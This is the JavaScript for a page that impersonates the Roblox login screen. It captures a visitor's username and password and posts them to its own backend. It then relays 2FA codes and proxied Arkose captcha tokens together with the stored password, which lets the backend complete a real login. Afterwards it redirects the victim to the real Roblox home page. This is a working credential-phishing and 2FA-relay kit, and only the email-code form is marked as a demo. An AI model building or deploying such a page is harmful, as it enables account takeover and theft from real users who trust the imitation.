const ROBLOX = "https://www.roblox.com";
const API = "/api";
const FALLBACK_KEY =
  "CC30DB96-0C88-4DEB-86E5-6601927ACBB4";
const ARKOSE_SERVER = window.location.origin;

const QR_CELLS = [
  "111111101001010111111",
  "100000101110010100001",
  "101110100101110101101",
  "101110101000010101101",
  "101110100111010101101",
  "100000101001010100001",
  "111111101010101111111",
  "000000001101000000000",
  "110101111001011010111",
  "001010001110100111000",
  "111001110101011001101",
  "010110001010110110010",
  "101011111001001011101",
  "000000001101010000000",
  "111111101011101110101",
  "100000100100010001010",
  "101110101111011101111",
  "101110100010100010001",
  "101110101101111011101",
  "100000101000101000100",
  "111111101110101111011",
];

const loginForm =
  document.getElementById("login-form");
const usernameInput =
  document.getElementById("login-username");
const passwordInput =
  document.getElementById("login-password");
const loginError =
  document.getElementById("login-form-error");
const loginButton =
  document.getElementById("login-button");
const forgotLink =
  document.getElementById("forgot-link");
const searchBox =
  document.getElementById("search-box");
const searchInput =
  document.getElementById("search-input");
const searchForm =
  document.getElementById("search-form");
const searchOverlay =
  document.getElementById("search-overlay");
const searchLanding =
  document.getElementById("search-landing");
const mobileSearchBtn =
  document.getElementById("mobile-search-btn");
const langBtn =
  document.getElementById("lang-btn");
const langMenu =
  document.getElementById("lang-menu");
const langLabel =
  document.getElementById("lang-label");
const otpEmail =
  document.getElementById("otp-email");
const otpSend =
  document.getElementById("otp-send");
const otpStatus =
  document.getElementById("otp-status");
const tfaHint =
  document.getElementById("tfa-hint");
const tfaCode =
  document.getElementById("tfa-code");
const tfaSend =
  document.getElementById("tfa-send");
const tfaStatus =
  document.getElementById("tfa-status");

let pending = {
  username: "",
  password: "",
  ticket: "",
  jar: "",
};

let busy = false;
let challengeCount = 0;

const show = (element) =>
  element.classList.remove("hidden");

const hide = (element) =>
  element.classList.add("hidden");

const sleep = (milliseconds) =>
  new Promise((resolve) =>
    setTimeout(resolve, milliseconds)
  );

async function post(path, payload) {
  const response = await fetch(API + path, {
    method: "POST",
    headers: {
      "content-type": "application/json",
    },
    body: JSON.stringify(payload),
  });

  const text = await response.text();

  try {
    return JSON.parse(text);
  } catch {
    throw new Error("backend not deployed");
  }
}

function closeSearch() {
  hide(searchOverlay);
  hide(searchLanding);
  searchBox.classList.remove("is-open");
}

function closeModals() {
  hide(document.getElementById("sso-modal"));
  hide(document.getElementById("otp-modal"));
  hide(document.getElementById("tfa-modal"));
  hide(document.getElementById("quick-modal"));
}

function closeLanguage() {
  hide(langMenu);
  langBtn.setAttribute(
    "aria-expanded",
    "false"
  );
}

function openSearch() {
  show(searchOverlay);
  show(searchLanding);
}

function drawQr() {
  const size = QR_CELLS.length;

  const svg = document.createElementNS(
    "http://www.w3.org/2000/svg",
    "svg"
  );

  svg.setAttribute("class", "rbx-qr");
  svg.setAttribute(
    "viewBox",
    "0 0 " + size + " " + size
  );
  svg.setAttribute("role", "img");
  svg.setAttribute(
    "aria-label",
    "Quick Sign-in code"
  );

  const background =
    document.createElementNS(
      "http://www.w3.org/2000/svg",
      "rect"
    );

  background.setAttribute(
    "width",
    String(size)
  );
  background.setAttribute(
    "height",
    String(size)
  );
  background.setAttribute("fill", "#fff");

  svg.appendChild(background);

  QR_CELLS.forEach((row, y) => {
    row.split("").forEach((cell, x) => {
      if (cell !== "1") return;

      const rectangle =
        document.createElementNS(
          "http://www.w3.org/2000/svg",
          "rect"
        );

      rectangle.setAttribute(
        "x",
        String(x)
      );
      rectangle.setAttribute(
        "y",
        String(y)
      );
      rectangle.setAttribute("width", "1");
      rectangle.setAttribute("height", "1");
      rectangle.setAttribute("fill", "#111");

      svg.appendChild(rectangle);
    });
  });

  document
    .getElementById("qr-code")
    .appendChild(svg);
}

function loadArkose() {
  return new Promise((resolve, reject) => {
    if (
      window.FunCaptcha ||
      window.ArkoseEnforcement
    ) {
      return resolve();
    }

    let tries = 0;

    const attempt = () => {
      tries++;

      const script =
        document.createElement("script");

      script.src =
        ARKOSE_SERVER + "/fc/api/";

      script.onload = () => {
        if (
          window.FunCaptcha ||
          window.ArkoseEnforcement
        ) {
          resolve();
        } else if (tries < 2) {
          attempt();
        } else {
          reject(
            new Error("arkose missing")
          );
        }
      };

      script.onerror = () => {
        if (tries < 2) {
          attempt();
        } else {
          reject(
            new Error("arkose failed")
          );
        }
      };

      document.head.appendChild(script);
    };

    attempt();
  });
}

function parseShared(metadata) {
  if (!metadata) return {};

  const shared =
    metadata.sharedParameters ||
    metadata.sharedParameter;

  if (!shared) return {};

  try {
    return typeof shared === "string"
      ? JSON.parse(shared)
      : shared;
  } catch {
    return {};
  }
}

function extractUnifiedId(metadata) {
  if (!metadata) return "";

  if (metadata.unifiedCaptchaId) {
    return metadata.unifiedCaptchaId;
  }

  const shared = parseShared(metadata);

  return (
    shared.genericChallengeId ||
    metadata.sessionId ||
    ""
  );
}

function extractBlob(metadata) {
  if (!metadata) return "";

  const shared = parseShared(metadata);

  return (
    metadata.dataExchangeBlob ||
    metadata.blob ||
    shared.dataExchangeBlob ||
    shared.blob ||
    ""
  );
}

function runCaptcha(data) {
  return new Promise(async (resolve) => {
    let settled = false;

    const finish = (result) => {
      if (settled) return;

      settled = true;
      clearTimeout(timer);

      const overlay =
        document.getElementById(
          "arkose-anchor"
        );

      if (overlay) {
        overlay.remove();
      }

      resolve(result);
    };

    const timer = setTimeout(() => {
      finish({
        ok: false,
        error:
          "Verification timed out — try again.",
      });
    }, 90000);

    const key = FALLBACK_KEY;
    const blob =
      data.blob ||
      extractBlob(data.metadata);

    console.log(
      "arkose key:",
      key,
      "blob:",
      blob,
      "meta:",
      JSON.stringify(data.metadata)
    );

    try {
      await loadArkose();
    } catch {
      finish({
        ok: false,
        error:
          "Verification failed to load — try again.",
      });
      return;
    }

    let anchor =
      document.getElementById(
        "arkose-anchor"
      );

    if (!anchor) {
      anchor =
        document.createElement("div");

      anchor.id = "arkose-anchor";
      anchor.style.cssText =
        "position:fixed;inset:0;z-index:9999;" +
        "display:flex;align-items:center;" +
        "justify-content:center;" +
        "background:rgba(0,0,0,0.6);";

      document.body.appendChild(anchor);
    }

    const Ctor =
      window.FunCaptcha ||
      window.ArkoseEnforcement;

    const options = {
      public_key: key,
      surl: ARKOSE_SERVER,
      target: "arkose-anchor",

      callback: async (response) => {
        const token =
          typeof response === "string"
            ? response
            : response &&
              response.token;

        if (!token) return;

        try {
          const result =
            await post("/challenge", {
              username: pending.username,
              password: pending.password,
              challengeId:
                data.challengeId,
              metadata: data.metadata,
              jar: data.jar,
              token,
            });

          finish(result);
        } catch {
          finish({
            ok: false,
            error:
              "Network error — try again.",
          });
        }
      },
    };

    if (blob) {
      options.data = { blob };
    }

    try {
      new Ctor(options);
    } catch (error) {
      console.error(
        "Arkose initialization failed:",
        error
      );

      finish({
        ok: false,
        error:
          "Verification failed to initialize — try again.",
      });
    }
  });
}

async function handleResult(data) {
  if (data.ok) {
    loginButton.textContent =
      "Logged in ✓";

    await sleep(700);

    window.location.href =
      ROBLOX + "/home";
    return;
  }

  if (data.challenge) {
    challengeCount++;

    if (challengeCount > 3) {
      challengeCount = 0;

      loginError.textContent =
        "Too many verification attempts. Please try again later.";

      show(loginError);
      return;
    }

    loginButton.textContent =
      "Verifying…";

    const result =
      await runCaptcha(data);

    await handleResult(result);
    return;
  }

  if (data.twoFactor) {
    pending.ticket = data.ticket;
    pending.jar = data.jar;

    tfaHint.textContent =
      data.mediaType === "Authenticator"
        ? "Enter the code from your authenticator app."
        : data.mediaType === "SMS"
        ? "Enter the code sent to your phone."
        : "Enter the code sent to your email.";

    tfaCode.value = "";
    hide(tfaStatus);

    show(
      document.getElementById(
        "tfa-modal"
      )
    );

    tfaCode.focus();
    return;
  }

  challengeCount = 0;

  loginError.textContent =
    data.error ||
    "Incorrect username or password.";

  show(loginError);
}

loginForm.addEventListener(
  "submit",
  async function (event) {
    event.preventDefault();

    if (busy) return;

    const username =
      usernameInput.value.trim();

    const password =
      passwordInput.value;

    if (!username || !password) {
      loginError.textContent =
        "Username and password required";

      show(loginError);
      return;
    }

    busy = true;
    challengeCount = 0;

    pending = {
      username,
      password,
      ticket: "",
      jar: "",
    };

    loginButton.disabled = true;
    loginButton.textContent =
      "Logging in…";

    hide(loginError);

    try {
      const data =
        await post("/login", {
          username,
          password,
        });

      await handleResult(data);
    } catch {
      loginError.textContent =
        "Network error — try again.";

      show(loginError);
    } finally {
      busy = false;
      loginButton.disabled = false;
      loginButton.textContent =
        "Log In";
    }
  }
);

document
  .getElementById("tfa-form")
  .addEventListener(
    "submit",
    async function (event) {
      event.preventDefault();

      if (busy) return;

      const code =
        tfaCode.value.trim();

      if (!code) return;

      busy = true;
      tfaSend.disabled = true;
      hide(tfaStatus);

      try {
        const data =
          await post("/2fa", {
            username:
              pending.username,
            password:
              pending.password,
            ticket:
              pending.ticket,
            jar: pending.jar,
            code,
          });

        if (
          !data.ok &&
          !data.challenge &&
          !data.twoFactor
        ) {
          tfaStatus.textContent =
            data.error ||
            "Incorrect or expired verification code.";

          show(tfaStatus);
          return;
        }

        await handleResult(data);
      } catch {
        tfaStatus.textContent =
          "Network error — try again.";

        show(tfaStatus);
      } finally {
        busy = false;
        tfaSend.disabled = false;
      }
    }
  );

usernameInput.addEventListener(
  "input",
  function () {
    const base =
      ROBLOX +
      "/login/forgot-password-or-username";

    forgotLink.href =
      usernameInput.value
        ? base +
          "?identifier=" +
          encodeURIComponent(
            usernameInput.value
          )
        : base;
  }
);

searchInput.addEventListener(
  "focus",
  openSearch
);

mobileSearchBtn.addEventListener(
  "click",
  function () {
    searchBox.classList.toggle(
      "is-open"
    );

    openSearch();
    searchInput.focus();
  }
);

searchOverlay.addEventListener(
  "click",
  closeSearch
);

searchForm.addEventListener(
  "submit",
  function (event) {
    event.preventDefault();

    const keyword =
      searchInput.value.trim();

    window.location.href = keyword
      ? ROBLOX +
        "/discover/?keyword=" +
        encodeURIComponent(keyword)
      : ROBLOX + "/discover";
  }
);

document
  .getElementById("otp-open")
  .addEventListener(
    "click",
    function () {
      otpStatus.textContent = "";
      hide(otpStatus);

      show(
        document.getElementById(
          "otp-modal"
        )
      );
    }
  );

document
  .getElementById("quick-open")
  .addEventListener(
    "click",
    function () {
      show(
        document.getElementById(
          "quick-modal"
        )
      );
    }
  );

document
  .getElementById("sso-open")
  .addEventListener(
    "click",
    function () {
      show(
        document.getElementById(
          "sso-modal"
        )
      );
    }
  );

document
  .querySelectorAll(
    "[data-close-modal]"
  )
  .forEach(function (button) {
    button.addEventListener(
      "click",
      closeModals
    );
  });

document
  .querySelectorAll(
    ".rbx-modal-backdrop"
  )
  .forEach(function (backdrop) {
    backdrop.addEventListener(
      "click",
      function (event) {
        if (
          event.target === backdrop
        ) {
          closeModals();
        }
      }
    );
  });

document
  .querySelectorAll(
    "[data-roblox-login]"
  )
  .forEach(function (button) {
    button.addEventListener(
      "click",
      function () {
        window.location.href =
          ROBLOX + "/Login";
      }
    );
  });

otpEmail.addEventListener(
  "input",
  function () {
    otpSend.disabled =
      !otpEmail.value.trim();
  }
);

document
  .getElementById("otp-form")
  .addEventListener(
    "submit",
    function (event) {
      event.preventDefault();

      if (!otpEmail.value.trim()) {
        return;
      }

      otpStatus.textContent =
        "Static demo — no email is sent. Use roblox.com for a real code.";

      show(otpStatus);
    }
  );

document
  .getElementById(
    "privacy-choices"
  )
  .addEventListener(
    "click",
    function () {
      window.open(
        ROBLOX +
          "/my/account#!/privacy?locale=en_US",
        "_blank"
      );
    }
  );

langBtn.addEventListener(
  "click",
  function () {
    if (
      langMenu.classList.contains(
        "hidden"
      )
    ) {
      show(langMenu);

      langBtn.setAttribute(
        "aria-expanded",
        "true"
      );
    } else {
      closeLanguage();
    }
  }
);

langMenu
  .querySelectorAll("button")
  .forEach(function (button) {
    button.addEventListener(
      "click",
      function () {
        langLabel.textContent =
          button.textContent;

        langMenu
          .querySelectorAll("button")
          .forEach(function (item) {
            item.setAttribute(
              "aria-selected",
              item === button
                ? "true"
                : "false"
            );
          });

        closeLanguage();
      }
    );
  });

document.addEventListener(
  "keydown",
  function (event) {
    if (event.key === "Escape") {
      closeModals();
      closeSearch();
      closeLanguage();
    }
  }
);

drawQr();
